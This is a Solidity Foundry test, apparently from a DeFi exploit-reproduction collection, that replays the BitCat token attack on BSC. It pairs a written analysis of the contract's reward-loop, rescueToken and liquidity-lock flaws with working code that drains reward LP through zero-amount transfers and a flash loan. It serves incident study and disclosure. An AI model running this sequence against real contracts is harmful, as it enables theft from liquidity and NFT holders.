// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~4.3K USD to the attacker (2,600.80 USDT in, 6,942.42 USDT out over 107 transactions in 7 minutes); 854.76M of the 925.34M BitCat/USDT LP held for LP-holder and NFT-holder rewards was taken
// Attacker : https://bscscan.com/address/0x54ef12b5f7acff7334afe20324d817686d7268eb (EOA, tx sender; it runs delegated code)
// Attack Contract : https://bscscan.com/address/0x8bdf54a124842066ad32fe1b049b4cf095ff2d5c (zero-amount transfer loop)
// Vulnerable Contract : https://bscscan.com/address/0xf01a088dc56006fc7b2bb084092eb7e4b9734ca7
// Attack Tx : https://bscscan.com/tx/0x7e1c8044791250ebb0afe0834f6974d27cfae61199505ba6a764b05b23424e90 (cash-out: 854.76M LP burned)
//             https://bscscan.com/tx/0x80d19c28f47658692a633b05e61ee0656d4cd13e418671ce7f26ab1e680f7c43 (rescueToken)
//             https://bscscan.com/tx/0x710b69a7e0b367877bfd6b7f7082161deed41580ecabf5e8cb9d1967805305d3 (first of 100 loop txs)

// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0xf01a088dc56006fc7b2bb084092eb7e4b9734ca7#code (BitCat token)
// Victim : the LP that BitCat holds for rewards: 798.94M LP in the token contract (for LP holders) and 126.40M LP in
//          https://bscscan.com/address/0x39df4bcd78c2fc4456f31690ac13359de3657dc3 (highFeePool, for NFT holders);
//          the USDT leaves https://bscscan.com/address/0x6116cb1afb1231c90b722bd2c63e9e99dc3b66e0 (BitCat/USDT pair)

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133222103772229809
//
// BitCat (verified) adds liquidity from its fees and keeps the LP: 5/6 in the token contract, 1/6 in highFeePool.
// Every transfer to or from the pair calls _splitOtherToken2Ldx(), which takes 60% of the token contract's LP and
// pays the next 10 addresses of ldxUser
//     rewardAmount = pair.balanceOf(user).mul(thisAmount).div(tokenTotal)
// The share is the LP balance at that moment. There is no holding time, no record of what an address was already
// paid, and the trigger costs nothing: a transfer of 0 BitCat to the pair runs it. Paid LP raises the next payment.
// Three more open doors are used:
// - rescueToken(token, amount) is callable by anyone who sends 0.1 BNB; it moves all of highFeePool's LP (the NFT
//   holders' rewards) into the token contract, where the loop above pays it out to LP holders.
// - Removing liquidity sends the BitCat side to the dead address unless _haveLpAmount[to] covers the LP removed.
//   _haveLpAmount is credited in _transferFrom from the pair's USDT balance minus its reserve, so USDT sent
//   straight to the pair before a dust addLiquidity credits any amount.
// The attacker buys BitCat with 1,000 USDT and adds liquidity (5.9% of the LP supply, but far more than any other
// listed LP holder), calls rescueToken, then sends 100 transactions of 150 zero-amount transfers each. Its turn in
// the list of 2,234 comes once per 224 transfers and each turn pays it more. It ends with 92% of the reward LP,
// credits itself with flash-loaned USDT sent to the pair, burns the LP and sells the BitCat.
// This is not price manipulation: no price is moved and read. A reward reserve is paid out to a just-arrived LP
// holder by forcing the distribution loop, and the removal lock is bypassed.
// The whole sequence starts 873 blocks before the cash-out transaction, so the fork is at the block before the
// attacker's first buy, and each step runs at its own timestamp, as the attack's transactions did (BitCat divides
// the third transfer of one tx.origin in one second by 1,000).
// The attacker was an EOA and BitCat sends the BitCat of an addLiquidity to the dead address when its sender is not
// tx.origin. Here the test contract is the attacker, so it puts the BitCat into the pair with a plain transfer
// first (3% fee), then the USDT, and lets the router add a dust amount: that call still lists the sender as an LP
// holder and credits _haveLpAmount from the pair's USDT surplus, and the router's mint covers everything sent.
// The attacker's own USDT is bought with BNB on PancakeSwap; the USDT that credits _haveLpAmount for the reward LP
// comes from the same Lista Moolah flash loan as in the attack (4,112.35 USDT there, no fee). BUY is the attack's
// amount; the loan and the liquidity follow from state. The loop is 5,000 transfers, which is what fits in the gas
// limit of one forge test (about 184K gas each); they pay out 86% of the reward LP where the attack's 15,000 took 92%.
// testExploit: the full sequence.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IBitCat is IERC20 {
    function rescueToken(address tokenAddress, uint256 tokens) external payable returns (bool);
}

interface IPair is IERC20 {
    function getReserves() external view returns (uint112, uint112, uint32);
    function burn(address) external returns (uint256, uint256);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IRouter {
    function swapETHForExactTokens(uint256 amountOut, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory);
    function addLiquidity(address, address, uint256, uint256, uint256, uint256, address, uint256)
        external
        returns (uint256, uint256, uint256);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract BitCat_exp is BaseTestWithBalanceLog {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IBitCat constant BITCAT = IBitCat(0xf01a088dC56006fc7b2bB084092EB7e4b9734Ca7);
    IPair constant PAIR = IPair(0x6116Cb1afb1231C90b722bD2C63e9e99dC3b66e0); // token0 = USDT, token1 = BitCat
    address constant HIGH_FEE_POOL = 0x39dF4Bcd78C2Fc4456F31690Ac13359dE3657dC3;
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    uint256 constant BUY = 1000 ether; // USDT spent on the first buy, as in the attack
    uint256 constant DUST_BUY = 1 ether; // USDT for the BitCat used in the dust addLiquidity, as in the attack
    uint256 constant DUST_USDT = 1e15; // USDT side of the router's dust addLiquidity
    uint256 constant RESCUE_FEE = 0.1 ether; // BNB that rescueToken requires
    uint256 constant TRANSFERS = 5000; // zero-amount transfers; the attack sent 15,000 over 100 transactions

    uint256 funded;

    function setUp() public {
        vm.createSelectFork("bsc", 137_238_805 - 1);
        fundingToken = address(USDT);
        vm.label(address(USDT), "USDT");
        vm.label(address(BITCAT), "BitCat");
        vm.label(address(PAIR), "BitCat/USDT pair");
        vm.label(HIGH_FEE_POOL, "highFeePool");
        vm.label(address(ROUTER), "PancakeRouter");
        vm.label(address(MOOLAH), "Lista Moolah");
        USDT.approve(address(ROUTER), type(uint256).max);
        USDT.approve(address(MOOLAH), type(uint256).max); // Moolah pulls the loan back after the callback
        BITCAT.approve(address(ROUTER), type(uint256).max);
    }

    function testExploit() public balanceLog {
        int256 net = run();
        assertGt(net, 0);
    }

    function run() internal returns (int256 net) {
        uint256 rewardLpBefore = PAIR.balanceOf(address(BITCAT)) + PAIR.balanceOf(HIGH_FEE_POOL);
        (uint256 pairUsdtBefore,,) = PAIR.getReserves();

        // 1. Buy BitCat and add it as liquidity: the attacker becomes a listed LP holder.
        fund(BUY);
        swap(address(USDT), address(BITCAT), BUY);
        nextBlock();
        uint256 ownLp = addLiquidity(0);
        emit log_named_decimal_uint("LP minted to the attacker", ownLp, 18);
        emit log_named_decimal_uint("LP total supply", PAIR.totalSupply(), 18);
        emit log_named_decimal_uint("reward LP held by BitCat and highFeePool", rewardLpBefore, 18);
        nextBlock();

        // 2. Move the NFT holders' LP into the token contract (0.1 BNB goes to the project's address).
        BITCAT.rescueToken{value: RESCUE_FEE}(address(USDT), 0);
        nextBlock();

        // 3. Zero-amount transfers to the pair: each pays 10 listed LP holders from 60% of the token contract's LP.
        for (uint256 i = 0; i < TRANSFERS; i++) {
            BITCAT.transfer(address(PAIR), 0);
        }
        nextBlock();
        uint256 rewardLp = PAIR.balanceOf(address(this)) - ownLp;
        emit log_named_decimal_uint("reward LP paid to the attacker", rewardLp, 18);

        // 4. Credit _haveLpAmount for the reward LP with flash-loaned USDT and burn all the LP (in the callback).
        fund(DUST_BUY + DUST_USDT);
        swap(address(USDT), address(BITCAT), DUST_BUY);
        nextBlock();
        (uint256 r0,,) = PAIR.getReserves();
        uint256 loan = rewardLp * r0 / PAIR.totalSupply();
        MOOLAH.flashLoan(address(USDT), loan, "");
        emit log_named_decimal_uint("USDT flash loan sent to the pair", loan, 18);
        emit log_named_decimal_uint("BitCat received from the burn", BITCAT.balanceOf(address(this)), 18);
        nextBlock();

        // 5. Sell the BitCat.
        swap(address(BITCAT), address(USDT), BITCAT.balanceOf(address(this)));

        net = int256(USDT.balanceOf(address(this))) - int256(funded);
        (r0,,) = PAIR.getReserves();
        emit log_named_decimal_uint(
            "reward LP left in BitCat and highFeePool", PAIR.balanceOf(address(BITCAT)) + PAIR.balanceOf(HIGH_FEE_POOL), 18
        );
        emit log_named_decimal_uint("pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("pair USDT after", r0, 18);
        emit log_named_decimal_uint("own USDT put in", funded, 18);
        emit log_named_decimal_int("attacker net USDT (before the 0.1 BNB rescueToken fee)", net, 18);
    }

    function onMoolahFlashLoan(uint256 loan, bytes calldata) external {
        require(msg.sender == address(MOOLAH));
        addLiquidity(loan);
        PAIR.transfer(address(PAIR), PAIR.balanceOf(address(this)));
        PAIR.burn(address(this));
    }

    // Adds all of this contract's BitCat as liquidity, with `extraUsdt` more USDT than the pair's ratio asks for.
    // The BitCat goes in by a plain transfer and the USDT is sent to the pair; the router's dust addLiquidity then
    // credits _haveLpAmount from the whole USDT surplus and mints.
    function addLiquidity(uint256 extraUsdt) internal returns (uint256 lp) {
        uint256 dust = BITCAT.balanceOf(address(this)) / 1000;
        BITCAT.transfer(address(PAIR), BITCAT.balanceOf(address(this)) - dust);
        (uint256 r0, uint256 r1,) = PAIR.getReserves();
        uint256 usdt = (BITCAT.balanceOf(address(PAIR)) - r1) * r0 / r1;
        if (extraUsdt == 0) fund(usdt + DUST_USDT);
        USDT.transfer(address(PAIR), usdt + extraUsdt);
        ROUTER.addLiquidity(address(USDT), address(BITCAT), DUST_USDT, dust, 0, 0, address(this), block.timestamp);
        lp = PAIR.balanceOf(address(this));
    }

    // Buys `amount` USDT with the test contract's BNB: the attacker's own funds.
    function fund(uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (WBNB, address(USDT));
        ROUTER.swapETHForExactTokens{value: address(this).balance / 2}(amount, path, address(this), block.timestamp);
        funded += amount;
    }

    receive() external payable {}

    function nextBlock() internal {
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}
